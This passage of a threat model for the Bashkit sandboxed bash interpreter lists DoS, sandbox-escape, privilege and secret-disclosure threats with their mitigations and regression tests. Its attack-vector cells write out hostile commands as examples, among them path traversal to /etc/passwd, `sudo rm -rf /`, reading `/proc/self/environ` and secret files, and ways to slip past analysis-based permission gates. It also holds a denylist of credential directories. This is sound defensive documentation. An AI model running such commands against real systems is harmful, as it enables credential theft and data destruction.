| TM-DOS-157 | SQLite `:memory:` page growth, `.read` budget bypass, `pragma_*` TVF bypass & UTF-8 slice panic | `PRAGMA max_page_count` was never set, `.read` skipped cumulative `max_script_bytes`/`max_statements`/`consume_work`, `max_duration` was not clamped to `ExecutionDeadline`, `SELECT * FROM pragma_*` bypassed `pragma_deny`, `\x0b` was omitted from SQL noise, and `&s[..6]` in `pragma_name` panicked on multi-byte UTF-8 | Apply `PRAGMA max_page_count` on open, enforce cumulative script bytes/statement counts/work across `.read`, clamp `max_duration` to `ctx.remaining_deadline()`, reject `pragma_*` TVFs matching `pragma_deny`, treat `0x0b` as SQL whitespace, and slice bytes in `pragma_name` | **FIXED** |
| TM-DOS-158 | CPython WASM slot-wait hang, `poll_oneoff` overflow, uptime leak, redirect credential leaks & Monty `re` caps | `slots.acquire()` waited without a timer, `Instant::now() + wait` panicked on `u64::MAX`, `CLOCK_MONOTONIC` exposed host uptime, `same_host` ignored scheme/port and forwarded `extra_cookies` cross-origin, and Monty `re.sub`/`re.escape` omitted time/size checks | Wrap `slots.acquire()` with `tokio::time::timeout`, clamp `poll_oneoff` with `checked_add`/deadline, anchor `CLOCK_MONOTONIC` per invocation, compare `(scheme, host, port)` in `same_host` and drop `extra_cookies` cross-origin, and add `check_time_every` in Monty `re.sub` + `check_estimated_size` in `re.escape` | **FIXED** |
| TM-DOS-159 | Script-driven host fetches through a lazy filesystem | A script over a `LazyFs` mount (Rust `LazyProvider`, Node `FileSystem.lazy()`) walks or reads a large remote tree, invents paths, re-reads oversized files, or keeps provider calls pending to exhaust host memory, workers or the callback queue; in Node, a sync call blocks the event loop while waiting on a callback | Core `LazyFs`: input paths are validated before recursive lookup; bounded directory copies are admitted entry by entry; only paths declared by a parent listing reach the provider; entry names pass `validate_path` (TM-DOS-013/015) and may not contain `/` or `\`; one listing is capped at 100k entries and all cached listings at 1M; a declared size over `max_file_size` is rejected before fetching and providers receive the byte limit; oversized or missing results are cached negatively (capped); file content is bounded by `max_total_bytes`/`max_file_count` with oldest-first eviction (files too large for the cache are shared only with in-flight waiters); concurrent first reads share one call and its failure; the execution deadline drops pending calls, which are neither cached nor shared. Node binding: the TS dispatcher checks content size, entry count and a listing's encoded size (control characters and `\` rejected first) before encoding, and raw responses are length-checked before parsing; callbacks share the process-wide callback semaphore (#982); lazy handles mount directly, `toExternal()` is refused on lazy handles and on `bash.fs()`/callback `ctx.fs` of instances with lazy mounts, and lazy mounts are refused on instances whose filesystem was exported (both flags set only on success), so the blocking C ABI bridge never waits on a promise; sync access fails at once on the JS thread, and helper threads (sqlite `-backend vfs`) never call back and are served from the cache only, both checked before the per-path lock; reads inside an execution's task wait for a busy loop. Residual: cached listings are bounded by entry count, not bytes; provider call count is not capped (eviction can re-fetch); cancellation is cooperative, so `bash.cancel()` waits for pending calls; in Node a callback that never settles holds a semaphore permit until `timeoutMs`, and 10 concurrent callbacks that each await a nested execution needing a lazy read exhaust the semaphore (as for custom builtins, #982) until `timeoutMs`; sqlite turns a failed lazy read into an empty database. Python and Node `FileSystem.host()`: nothing is cached, so every script operation is a host call; one listing is capped at 100k entries, a whole file at `max_file_size` and a part at 1 MiB, all checked before copying out of Python and before encoding in Node; invalid names fail the listing. A running Python method is not interrupted by the timeout; Node calls follow the rules of lazy callbacks. Regressions: `crates/bashkit/src/fs/lazy/tests.rs`, `tests/integration/lazy_fs_tests.rs`, `crates/bashkit-js/__test__/lazy-fs.spec.ts`, `crates/bashkit-js/__test__/host-fs.spec.ts`, `crates/bashkit-python/tests/test_host_filesystem.py` | **MITIGATED** (residual noted) |
| TM-DOS-166 | Live shells of one script each get the whole memory limit | `MemoryBudget` was copied at every fork, so 60 background jobs with 5 MB each held 300 MB under a 10 MB limit; coprocs, pipeline stages and nested subshells did the same. The first change to a copied function map also cloned every syntax tree: 64 jobs that inherited 300 KB of function source reached 4 GB. Inherited variables, arrays, aliases, traps and `$@` were copied per fork without a charge | `ShellMemory` (`interpreter/shell_memory.rs`) adds what each live shell holds beyond its inheritance into one total that every check includes, and frees it when the shell drops. Inherited state has an allowance of 8 x `max_total_variable_bytes` (at least 4 MB) across live forks and in-place subshells; jobs and coprocs past it get `fork: Cannot allocate memory`. Forks of every kind lease `$@` and other owned state from `max_live_intermediate_bytes`. Function definitions are `Arc`-shared. Regressions: `shell_memory_security_tests`, `shell_memory::tests`, `limit_sweep_tests` | **MITIGATED** |
| TM-DOS-167 | What is built from text takes many times the size of the text | Limits counted source and input bytes only. Parsed shell code took up to about 500 times its source in the densest form (`:;` repeated), and running `eval`, `source`, `bash -c`, jobs and `$( )` held it with no charge: 50 jobs reached 1-2 GB. Tools did the same with their programs, regexes, lines and words: one dense 8 MB input took `sed` to 3.5 GB, `grep -f` to 3 GB, `python3` to 2.1 GB, `rg -f` to 1.9 GB, `ts` to 1.6 GB and `yq` to 1.4 GB, and each job added as much | `TreeSize` (`parser/tree_size.rs`) measures a parsed tree, and the parser frees spare capacity, so the worst case is about 165 times the source and real scripts take 15 to 40. `CodeMemory` (`interpreter/shell_memory.rs`) caps all live parsed code of an instance at 48 x `max_function_body_bytes` (at least 16 MB). `WorkMemory` (`limits.rs`) is one pool for the running commands of a request, 4 x `max_live_intermediate_bytes`; commands charge it from a count of lines, words or tokens before they build anything, and one that does not fit fails alone with `memory limit (N bytes) exceeded`. Patterns over 250 KB are refused before they are compiled. Expanded words of running commands are charged too. Remaining: `jq` undercounts empty containers, so an input of `{}` only takes about 385 MB. Regressions: `tool_memory_security_tests`, `tree_size::tests`, `search_common::tests`, `limits::tests` | **MITIGATED** |

**TM-DOS-051** is historical. The custom parser was deleted with the `yaml`
helper; the replacement `yq` parser/evaluator boundary is tracked by TM-DOS-101.

**TM-DOS-052** (mitigated): see table. Regression test:
`tests/threat_model_tests.rs::yaml_template_depth::tm_dos_052_template_if_depth_bomb`.

**Current Risk**: LOW, TM-DOS-029, TM-DOS-030, and TM-DOS-031 are all mitigated
(see the status table above). Their original write-ups are kept below for history.

**TM-DOS-029** (mitigated): exponentiation cast `i64` to `u32` (wrapping negatives), `i64::pow()`
panicked/hung on large exponents, shifts panicked when `right >= 64` or `< 0`, and `i64::MIN / -1`
panicked. Resolved with `wrapping_*` ops, masked shift amounts, clamped exponent
(`interpreter/mod.rs`); same `i64::MIN / -1` guard applied in `expr` (`checked_div`/`checked_rem`).

**TM-DOS-030** (fixed): `eval`, `source`, trap handlers, and alias expansion previously used
`Parser::new()`, ignoring configured `max_ast_depth` / `max_parser_operations`; now all use
`Parser::with_limits()`. Separately, `eval` and alias expansion now run their bodies via
`execute_script_body(.., run_exit_trap=false)` (like `source`) so they do not fire the EXIT trap
, previously `trap 'eval :' EXIT` could recurse one command per level until the budget aborted.
Parser limits now have typed errors. Trap handlers and other runtime reparses
propagate them instead of treating a failed parse as an empty fragment or an
ordinary shell error. Static analysis conservatively marks a fragment dynamic
when its reparse fails.

**TM-DOS-031** (mitigated): see table, linear backtracking for plain `*`, plus a recursion-depth cap for extglob nesting in `glob_match_impl` and a shared step budget for extglob backtracking
(`interpreter/glob.rs`).

**Implementation**: `timeout` 30s + `parser_timeout` 5s + `max_parser_operations` 100K in `limits.rs` (TM-DOS-023/024); `AWK_MAX_PARSER_DEPTH` 100 (`builtins/awk/parser.rs`) and `MAX_JQ_JSON_DEPTH` 100 (`builtins/jq/`) for TM-DOS-027; `MAX_LCS_CELLS` 10M (`builtins/diff.rs`) for TM-DOS-028.

jq value operations poll interruption during lifecycle traversals, since small
shared trees can require very large comparison/hash/format work. See
[Vendored jaq-json](../runtimes/jaq-json-vendor.md) for the tests and the unwind
requirement.

---

### 2. Sandbox Escape

#### 2.1 Filesystem Escape

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-ESC-001 | Path traversal | `cat ../../../etc/passwd` | Path normalization | **MITIGATED** |
| TM-ESC-002 | Symlink escape | `ln -s /etc/passwd /tmp/x` | Links are followed in the VFS namespace only: targets are VFS paths (absolute from the VFS root, `..` clamped there) and every resolved path goes back through mounts and `RealFs` containment; permission errors are never retried through resolution, so host-planted links inside a real mount stay blocked. Regressions: `fs::follow::tests::absolute_targets_stay_in_vfs`, `realfs_host_planted_symlink_is_not_followed_out`, `a_forged_symlink_cannot_reach_outside_the_vfs` | **MITIGATED** |
| TM-ESC-003 | Real FS access | Direct syscalls | No real FS by default; `RealFs` resolves every path beneath an open handle on the mount root (`cap-std`), rejecting `..`, absolute symlinks, and symlinks that climb above the root | **MITIGATED** |
| TM-ESC-004 | Mount escape | Mount real paths | MountableFs controlled | **MITIGATED** |
| TM-ESC-016 | Symlink escape via overlay rename | `ln -s /etc/passwd x; mv x y` | Overlay rename/copy preserve symlinks as symlinks | **FIXED** |
| TM-ESC-031 | Namespace source-root or policy escape | `..` or symlinks on a following backend escape a rebased source root or bypass a nested read-only mount | Normalize before longest-prefix selection; join only the stripped suffix; independently enforce both mutation endpoints; delegate `lstat` through all FS wrappers (`ReadOnlyFs`, `MountableFs`, `OverlayFs`, `RootFs`, `NamespaceFs`) and walk components beneath `source_root` via `lstat`/`read_link` to reject escaping or cross-mount symlinks | **MITIGATED** |
| TM-ESC-033 | Windows host-path namespace escape | A direct VFS/RealFs path preserves a drive-relative, drive-absolute, UNC, or device prefix; `root.join(path)` discards the configured root, or a symlink/junction redirects an existing prefix | Shared POSIX VFS normalization discards host prefixes before backend joins; RealFs resolves the normalized relative path beneath its root directory handle (TM-ESC-035); drive-relative symlink targets are rejected; Windows CI exercises alternate separators, case behavior, root-prefix siblings, reparse points, and missing descendants | **MITIGATED** |
| TM-ESC-035 | RealFs check/use race | On a writable mount a script swaps a checked directory for a pre-existing outward symlink between the containment check and the kernel operation on the re-joined host pathname | Every RealFs operation is a single call relative to the root directory handle (`cap-std`: openat2 `RESOLVE_BENEATH` on Linux, per-component no-follow walks elsewhere); no host pathname is checked and later reused; `write_atomically` and `append_atomically` mask permissions with `& 0o777` (TM-ESC-010) and reject non-regular host files (FIFOs/devices) before opening. Regressions: `security_parent_swap_race_cannot_escape_root`, `write_and_append_strip_special_mode_bits`, `realfs_rejects_host_fifo_without_blocking` | **MITIGATED** |
| TM-ESC-034 | Host mount resolver traversal | An embedder passes `/workspace/../secret` to `host_path_for`, and an unnormalized suffix escapes the selected host mount when joined | Normalize mount points and lookup paths with the shared POSIX VFS normalizer before longest-prefix selection and host joining | **MITIGATED** |
| TM-ESC-036 | `patch` builtin path traversal or hunk overflow panic | Unified diff headers supply absolute paths (`//secret.txt`), backslashes, drive prefixes, symlink-traversing paths, or `usize::MAX` hunk offsets | Reject empty, absolute, backslash, drive-prefix, and `..` paths in `validate_path`; reject diff-header targets traversing symlinks under `cwd` via `lstat`; use `checked_add` for hunk end indices. Regressions: `test_patch_rejects_absolute_and_backslash_paths`, `test_patch_rejects_symlink_traversal`, `test_apply_hunks_handles_usize_max_start_without_panic` | **MITIGATED** |
| TM-FS-013 | Permissive RealFs mount default | `mount_real_readonly_at("/", …)` exposes whole host without `allowed_mount_paths` | Allowlist-first: `/`, `/etc`, `/root`, `/Users`, `/home`, `/dev`, `/proc`, `/sys`, `/run`, `/var/run`, `/boot`, `/private`, Windows drive/share-qualified `Users` trees, and any path component matching `.ssh`, `.aws`, `.kube`, `.docker`, `.gnupg`, `.gcloud` are refused unless explicitly allowlisted. Secret components match case-insensitively on Windows. The C ABI, Node (`bashkit-js`), and Python (`bashkit-python`) bindings enforce the same denylist (`bashkit::is_sensitive_mount_path`) for config-time and live runtime mounts (`FileSystem.real`, `Bash.mount`, `BashTool.mount`), where a sensitive root additionally requires an exact allowlist entry — a broad parent entry (e.g. the home directory) is not consent to expose `.ssh` etc. | **MITIGATED** |
| TM-FS-014 | Partial filesystem mutation | Failed write/copy or copy-delete move corrupts/replaces a destination, duplicates a source, or consumes retained quota | `FileSystem` failure-atomicity contract; locked in-memory rename; MountableFs restores cross-mount destinations while NamespaceFs rejects cross-mount rename; RealFs stages and flushes sibling files before rename; failpoint and conformance regressions | **MITIGATED** |
| TM-FS-015 | Partial archive extraction | A late traversal, malformed header, or size failure leaves earlier attacker-controlled files behind | Tar validates the complete archive and per-file limits before its first VFS mutation; conformance regression uses a valid entry followed by traversal | **MITIGATED** |
| TM-FS-016 | yq in-place partial or destructive update | Parse, evaluation, serialization, or write failure truncates the source; predictable temporary names permit collisions | Complete evaluation and bounded serialization first; write a random sibling temporary file, preserve mode, and rename only after success; if the backend refuses the hidden temporary (dot-path policies, file-count limits), fall back to one all-or-nothing `write_file` of the target plus mode restore (`sed_inplace_policy_tests`); failpoint regressions cover allocation, all backend-write classes, chmod, rename, original-byte retention, and temporary cleanup | **MITIGATED** |
| TM-FS-017 | JS host filesystem widens the sandbox to embedder storage | `new Bash({ fs })` in the wasm bindings routes every VFS operation into embedder-supplied JS, so a script reaches whatever that object exposes | Paths are normalized by `PosixFs` before any host call, and `read_file` rejects host-reported symlinks before delegating to a potentially symlink-following host read. The host object remains the security boundary and is the embedder's to scope (mount root, allowlist, read-only). Reads and writes bypass the in-memory quotas, see the FS-quota scope note in §1 | **ACCEPTED** (embedder-scoped, opt-in) |
| TM-FS-018 | Unintended directory mutation | An empty file operand resolves to the working directory or filesystem root | Mutating builtins and traversal validate explicit names before path resolution. The VFS rejects raw empty paths at mount and adapter boundaries. RealFs refuses removal and rename of its configured host root. Regression tests check exit status and preservation of existing files in memory and on disposable host mounts. | **MITIGATED** |
| TM-FS-019 | Java filesystem widens the sandbox to embedder storage | `fileSystem(path)` in the Java binding gives the guest any `java.nio` filesystem as `/`, and routes every file operation to it | The default root is a private in-memory filesystem. A caller-supplied root is the embedder's to scope (an in-memory filesystem, or a dedicated directory with no links out of it), and gets only the filesystem limits the embedder sets (TM-DOS-160) | **ACCEPTED** (embedder-scoped, opt-in) |
| TM-FS-020 | `username` escapes the home folder | `username("../../x")` gives `$HOME` `/home/../../x`; a host that makes the home folder below a root of its own, as the Java binding does, would create it outside | `validate_username` in core: one path segment, so no `/`, `\`, NUL, `.` or `..`, and not empty. A shell built with another name refuses every script (`an_invalid_username_refuses_every_script`). The bindings call the same function to report it when the shell is made, and Java checks it as well (`BashTest.usernameStaysUnderTheRoot`) | **MITIGATED** |
| TM-FS-021 | Builder files change the mode of host mounts | With any `mount_text`/`files=` entry, the copy-on-write layer for those files lay over the host mounts: writes into a read-only mount succeeded in memory, and writes into a writable one never reached the host (#3314) | That layer is below the host mounts; `MountableFs::with_root_paths` lets only the given files show through. The same script gives the same results with and without files (`text_mounts_leave_the_mode_of_host_mounts_alone`) | **MITIGATED** |

**Current Risk**: The public VFS write paths and overlay upper layer now enforce configured quotas (TM-ESC-012, TM-ESC-013).

**Implementation**: `fs/memory.rs` - `normalize_path()` function
- Collapses `..` components at path boundaries
- Ensures all paths stay within virtual root

| TM-ESC-012 | VFS limit bypass via public API | `add_file()` / `restore()` skip `validate_path()` and `check_write_limits()` | `InMemoryFs::add_file` and `InMemoryFs::restore` (`fs/memory.rs:704,832`) now run `validate_path` and `check_write_limits` like every other write path | **MITIGATED** |
| TM-ESC-013 | OverlayFs upper() exposes unlimited FS | `OverlayFs::upper()` returns `InMemoryFs` with `FsLimits::unlimited()` | `OverlayFs::with_limits` constructs the upper layer via `InMemoryFs::with_limits(limits.clone())`, mirroring the overlay's limits onto upper. `add_file()` / `restore()` on that upper now run `validate_path` + `check_write_limits` (TM-ESC-012), so direct `upper()` writes are bounded by the same quota | **MITIGATED** |
| TM-ESC-014 | BashTool custom builtins lost after first call | `std::mem::take` empties builtins on first `execute()`, removing security wrappers | Arc-cloned builtins survive across calls | **FIXED** |

**TM-ESC-012 / TM-ESC-013**: see table rows, both originally allowed any code with `InMemoryFs`
access (or `overlay.upper()`) to bypass all limits; now every public write path runs
`validate_path` + `check_write_limits` and the upper layer mirrors the overlay's limits.

**TM-ESC-014**: Fixed, `BashTool::create_bash()` clones `Arc`-wrapped builtins instead of
`std::mem::take`, so custom builtins persist across calls. See `tool.rs:659-662`.

**TM-ESC-016**: Fixed. `OverlayFs::rename` and `copy` previously used `read_file()` + `write_file()`
which silently failed on symlinks (since `read_file` intentionally doesn't follow symlinks per
TM-ESC-002). A symlink could not be renamed at all, but the underlying design gap meant any future
relaxation of symlink-following policy could expose the target. Fix: `rename`/`copy` now detect
symlinks via `stat()` and use `read_link()` + `symlink()` to preserve them. Same fix applied to
`MountableFs` cross-mount operations. See `fs/overlay.rs` and `fs/mountable.rs`.

**TM-ESC-031**: `NamespaceFs` validates and normalizes each visible path before
mount selection. Rebasing joins only a component-stripped suffix beneath the
normalized source root. Nested mounts are selected after normalization, and
each mutating endpoint is checked independently. Regression tests:
`tm_esc_031_namespace_normalizes_without_source_or_nested_mount_escape`,
`tm_esc_031_namespace_readonly_mount_denies_every_mutation_without_bypass`, and
`tm_esc_031_namespace_rejects_invalid_paths_and_protects_namespace_nodes`.

**TM-ESC-033**: The VFS is POSIX-rooted even on Windows. The shared normalizer
removes Windows host namespace prefixes before `RealFs` resolves the remaining
relative path beneath its root directory handle, so symlink/junction targets,
root-prefix siblings, and missing suffixes cannot escape (TM-ESC-035). `windows_containment_*` tests run continuously on a
Windows runner; drive roots are also sensitive mounts under TM-FS-013.
VFS paths must never be built with the host separator: `crates/bashkit/clippy.toml`
bans `Path::join`/`PathBuf::push` outside scoped host-path code, because a
`\`-joined `/dev\stderr` slipped past the interpreter's device match (#2933).

**TM-ESC-035**: `RealFs` previously canonicalized a path (or its parent),
checked the root prefix, and then issued a separate syscall on the returned
pathname. A script on a read-write mount with a pre-existing outward symlink
could race that window by renaming the symlink over a checked directory, then
read, replace, rename, remove, chmod, or retimestamp host objects outside the
root (Defense Factory finding, 2026-11). `RealFs` now holds a `cap_std::fs::Dir`
for the root and passes only normalized relative paths to it, so resolution and
the operation are one kernel call that cannot leave the root. A side effect:
absolute host symlinks inside a mount no longer resolve, even when they point
back into the root; `read_link`/`stat` still report them. The regression test
races the swap from a second thread for two seconds and asserts no read, write,
or chmod lands outside the root.

**TM-ESC-034**: `HostMounts` normalizes both recorded VFS mount points and each
absolute lookup path before matching. Parent components therefore affect mount
selection exactly as they do for VFS operations and never reach the host-path
join. Regression tests: `parent_components_are_normalized_before_mount_selection`
and `mount_points_are_normalized_when_the_table_is_built`.

#### 2.2 Process Escape

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-ESC-005 | Shell escape | `exec /bin/bash` | exec runs command within VFS sandbox then exits (no real process replacement); host binaries unreachable. `/bin/bash` and `/bin/sh` are root-filesystem stubs that re-enter the in-process interpreter | **MITIGATED** |
| TM-ESC-006 | Subprocess | `./malicious` | Script execution runs within VFS sandbox (no host shell) | **MITIGATED** |
| TM-ESC-007 | Background proc | `malicious &` | Background not implemented | **MITIGATED** |
| TM-ESC-008 | eval injection | `eval "$user_input"` | eval runs in sandbox (builtins only) | **MITIGATED** |
| TM-ESC-015 | bash/sh escape | `bash -c "malicious"` | Sandboxed re-invocation (no external bash) | **MITIGATED** |
| TM-ESC-030 | mount-rw exposure to untrusted automation | Running untrusted scripts with `--mount-rw /` | CLI docs mark `--mount-rw` as sandbox-breaking; recommend `--mount-ro` when host access is needed | **MITIGATED** |
| TM-ESC-032 | Host permission gate bypass via static analysis | A host gates execution on `analyze()` results and treats "no disallowed command in `commands`" as safe. Static analysis cannot resolve `$cmd`, `${arr[0]}`, `$(echo rm)`, arithmetic-expansion command substitutions, `eval`/`source` payloads, function/alias rebinding, or a walk truncated at `MAX_ANALYSIS_NODES`, so a script can pass the check and dispatch something else. Externally reported (2026-12): wrappers (`builtin eval`, `command eval`), `trap` actions and aliases ran code while analysis reported a transparent script; the same class covered `${x@P}`, prompt variables, reparsed parameter operands, arithmetic subscripts and computed `declare` names, completion callbacks, `find -exec`/`xargs`/`awk`/`make`/`man`, scripts by path, and functions/aliases from an earlier call | Completeness invariant: every command the interpreter can dispatch is in `commands` or the script is opaque. Wrappers (`builtin`, `command`, `exec`, `env`, `timeout`, `nohup`, `nice`, `flock`, `sudo`, `busybox`, `stdbuf`, `xargs`, `find -exec`, `man`) are resolved with the builtins' own argument parsers and the wrapped command is reported as its own entry (computed option or name: dynamic); `trap` actions, alias definitions, prompt-variable writes, `${x@P}`, completion/`mapfile -C` callbacks, scripts by path, `make`, and command-running `awk` set `has_interpreter_reentry`; parameter operands and the keys of array reads are reparsed and walked; arithmetic/subscript substitutions and computed declaration names are dynamic; `Bash::analyze` and `BuiltinContext::analyze` (a builtin analyzing against its live shell) share one check (`SessionCode`) that flags earlier-call functions, aliases, traps and prompt variables (a nameref'd prompt variable counts), and names that are no builtin; the builtin call charges the request work budget. `analyze()` reports unresolved names as `null` (never as a name), marks arithmetic-expansion `$()`/backtick substitutions as dynamic, sets `has_dynamic_commands` / `has_interpreter_reentry` / `truncated`, and exposes `is_opaque()` that ORs the three; parse failure is an `Err`, not an empty analysis, including malformed `$(...)` bodies and unterminated quote segments embedded in words. Analysis also rejects the five raw control bytes reserved as internal lexer/expansion sentinels; execution continues accepting them for Bash compatibility and security regression coverage. The parser keeps malformed substitutions until it can raise a hard error and verifies every quote segment closes. Analysis rejects a name whose characters are not present in source order, catching malformed heredoc reinjection while allowing quote/escape span joining (`u"3"` becomes `u3`); ANSI-C `$'...'` decoding is exempt. Documented as advisory-only in `crates/bashkit/docs/script-analysis.md` and [Script Analysis](../integrations/script-analysis.md), with the `before_tool` hook (resolved command name at dispatch) as the enforcement backstop. Regression tests: `builtin_analyze_tests::*` (builtin/host parity, live state, limits, budget, isolation), `analysis_opacity_security_tests::*` (differential: every dispatched command vs analysis, with a `canary` builtin), proptest `no_hidden_dispatch_through_wrappers`, `analysis::tests::*` in `src/analysis.rs`, `script_analysis::{rejects_dynamic_dispatch, rejects_eval_and_source, rejects_shell_re_entry, rejects_unparseable_scripts, large_script_truncates_and_stays_opaque, hook_catches_what_analysis_cannot_resolve, malformed_syntax_never_invents_a_command_name, malformed_literal_boundaries_are_rejected_by_analysis, valid_quote_and_escape_removal_can_join_command_name_spans}`; proptest invariants `analyze_command_name_characters_come_from_source`, `analysis_covers_every_dispatched_command`, `runtime_resolved_scripts_are_opaque`; fuzz target `analyze_fuzz` | **MITIGATED** (advisory API) |
**Current Risk**: LOW - No external process execution capability

**Implementation**: Unimplemented commands return bash-compatible error:
- Exit code: 127
- Stderr: `bash: <cmd>: command not found`
- Script continues execution (unless `set -e`)

**bash/sh Re-invocation** (TM-ESC-015): `bash` and `sh` re-invoke the virtual interpreter,
never an external process. `bash -c "cmd"` / `bash script.sh` run in-process with shared
resource limits and VFS; `bash --version` returns Bashkit version, never real bash info.

**Text in builtin arguments** (TM-ESC-032, L-ARITH-003): `unset` and `declare` expand the key or
list in an argument that has already been expanded. While they do, the interpreter refuses any
command or assignment at the point where it would start (`refuse_in_argument_text`), so data
such as `k='$(cmd)'; unset "m[$k]"` runs nothing, however it is spelled. The operand is undone,
including a local it created. `analyze()` treats a write to a prompt variable as code:
assignments, builtins, `for`/`select`, `${PS4:=…}`, namerefs, and, in a script that may trace,
computed names. Regression tests:
`argument_text_security_tests`, `analysis_opacity_security_tests::{prompt_variable_writes_are_opaque, expanded_arguments_run_no_command}`.

**Words that expand before a command sees them** (TM-ESC-032): brace expansion and globs can add
the option or the name that makes a command run another one (`timeout {5,cmd}`, `find . -exe? cmd ';'`).
`analyze()` brace-expands arguments with the interpreter's own expander, bounded per analysis
(TM-DOS-022), and treats a glob as computed. `compgen -W` lists and `fc -s` count as code. The
generated tests in `analysis_differential_tests` compare `analyze()` with what really ran.

**Commands that change what another one means** (TM-ESC-032): a name that is no builtin runs a
script file from `PATH` unless a function has it at that moment, so a function explains a call only
if every call surely reaches it (`Walker::reached_functions`; not `f; f() { :; }`, `command f`).
A declared value that splits (`declare {v,w}=$y`, `declare "v="$y`) can name `PS4`, so it is a
write to an unknown name. A runner may rewrite the words it runs (`busybox /x/cmd`,
`xargs -I ls env ls`, `find … -exec` up to a `+` after `{}`), so analysis reads them with the
runner's own parser. Regression tests:
`analysis_opacity_security_tests::{calls_that_may_miss_their_function_are_opaque, a_declared_value_sets_no_other_variable, rewritten_command_words_are_seen_through}`;
`analysis_differential_tests::drawn_programs_hide_nothing` searches for more, nightly with a new seed.
The scripts of the public advisory GHSA-9c69-62g2-45gm (fixed in 0.26.0) are
`analysis_opacity_security_tests::ghsa_9c69_62g2_45gm_scripts_hide_nothing`.
The interpreter also changes the quotes of an operand (`${n:-\$$(cmd)}`) before it parses it.
`analyze()` reads operands with the same code (`Interpreter::operand_as_expanded`).

**Script Execution by Path** (TM-ESC-006): scripts run by absolute/relative path or `$PATH`
search stay within the virtual interpreter, no OS subprocess. File must exist in VFS with
execute permission (mode & 0o111); exit 127 missing / 126 non-executable; a shebang naming a
registered non-shell builtin runs that builtin on the script path (same sandbox as typing
`python3 script`), any other shebang is stripped;
`$0`/`$1..N` via call frame; resource limits and VFS constraints apply.

#### 2.3 Privilege Escalation

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-ESC-009 | sudo/su | `sudo rm -rf /` | `sudo` runs the command as the same sandbox user (no identity or permission change, L-SUDO-001); `su`/`doas` not implemented | **MITIGATED** |
| TM-ESC-010 | setuid | Permission changes | Virtual FS, no real perms. On a read-write real mount `RealFs::chmod` passes only `mode & 0o777` to the host, so setuid/setgid/sticky never land on host files; `RealFs::copy` strips them from the copied file too. Regression: `realfs_chmod_drops_special_bits`, `realfs_copy_drops_special_bits` | **MITIGATED** |
| TM-ESC-011 | Capability abuse | Linux capabilities | Runs in-process | **MITIGATED** |

**Current Risk**: NONE - No privilege operations available

---

### 3. Information Disclosure

#### 3.1 Secrets Access

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-INF-001 | Env var leak | `echo $SECRET_KEY` | Env vars caller-controlled | **CALLER RISK** |
| TM-INF-002 | File secrets | `cat /secrets/key` | Virtual FS isolation | **MITIGATED** |
| TM-INF-003 | Proc secrets | `/proc/self/environ` | Only a static synthetic /proc (rootfs: cpuinfo, meminfo, version, loadavg, uptime, mounts); `self` and `1` are static copies of the virtual shell (uid 1000, no `environ`), never host data | **MITIGATED** |
| TM-INF-004 | Memory dump | Core dumps | No crash dumps | **MITIGATED** |

| TM-INF-013 | Host env leak via jq | jq now uses custom `$__bashkit_env__` variable, not `std::env` |, | **FIXED** (2026-03 audit verified) |
| TM-INF-014 | Real PID leak via $$ | `$$` now returns virtual PID (1) instead of real process ID |, | **FIXED** (2026-03 audit verified) |
| TM-INF-015 | URL credentials in errors | Allowlist "blocked" error echoes full URL including credentials | `network/allowlist.rs::redact_url` strips userinfo from the URL before formatting the `URL not in allowlist: …` error; covered by `test_redact_url_strips_credentials` and `test_blocked_message_no_credentials` | **MITIGATED** |
| TM-INF-016 | Internal state in error messages | `std::io::Error`, reqwest errors, Debug-formatted errors leak host paths/IPs/TLS info | `sanitize_error_message()` strips paths/IPs/TLS; `Error::network_sanitized()` wraps reqwest | **FIXED** |
| TM-INF-019 | `envsubst` exposes all env vars | `envsubst` substitutes `$VAR`/`${VAR}` from `ctx.env`, scripts can probe any env var | Same as TM-INF-001 (caller controls env) | **CALLER RISK** |
| TM-INF-020 | `template` exposes env vars via `{{var}}` | Template builtin looks up variables from env as fallback after shell vars and JSON data | Same as TM-INF-001 (caller controls env) | **CALLER RISK** |
| TM-INF-021 | Stack backtrace information disclosure | Panics leak internal source paths, dependency versions, and function names via stderr | Custom panic hook suppresses backtraces in CLI | **MITIGATED** |
| TM-INF-022 | Library Debug shapes leak via stderr | Builtins wrapping external libs (jaq, regex, serde_json, semver, chrono, …) formatted errors with `{:?}`, dumping internal struct shapes (e.g. the jaq `File` struct incl. spliced compat-defs source) into agent-visible stderr | Three-layer enforcement, all run by `cargo test`: (1) static, `builtins::tests::no_debug_fmt_in_builtin_source` forbids `{:?}` / `{:#?}` / `{name:?}` in every `crates/bashkit/src/builtins/*.rs` (per-line opt-out: `// debug-ok: <reason>`); (2) dynamic per-tool, each tool's `mod tests` calls `bashkit::testing::assert_no_leak` with malformed inputs; (3) fuzz, every cargo-fuzz target plus 5 proptest cases call `bashkit::testing::assert_fuzz_invariants` and check the same invariants on stderr/stdout | **FIXED** |
| TM-INF-023 | jq `halt` / `halt_error` terminate the host process | jaq-std 3.0's `halt(N)` raises `Exn::halt`, and `jaq_core::unwrap_valr` turns that into `std::process::exit()`; untrusted jq filters could exit the entire embedding process, escaping the `ExecResult` sandbox boundary (process-wide DoS). jaq-std's `stderr_empty`/`debug_empty` also wrote filter values to the host (`log`) | The jq run loop never calls `unwrap_valr`: it matches the exception itself and ends only the jq command, with the halt code as its exit status (jq semantics). `stderr`/`debug`/`halt_error` text goes to the command's stderr through a capped per-run buffer (`builtins/jq/messages.rs`), never the host. Regression tests in `builtins::jq::tests`: `halt_ends_the_command_not_the_host`, `halt_stops_remaining_inputs`, `halt_error_prints_message_and_exits`, `debug_output_is_capped`, `run_loop_never_calls_unwrap_valr` (static guard) | **FIXED** |
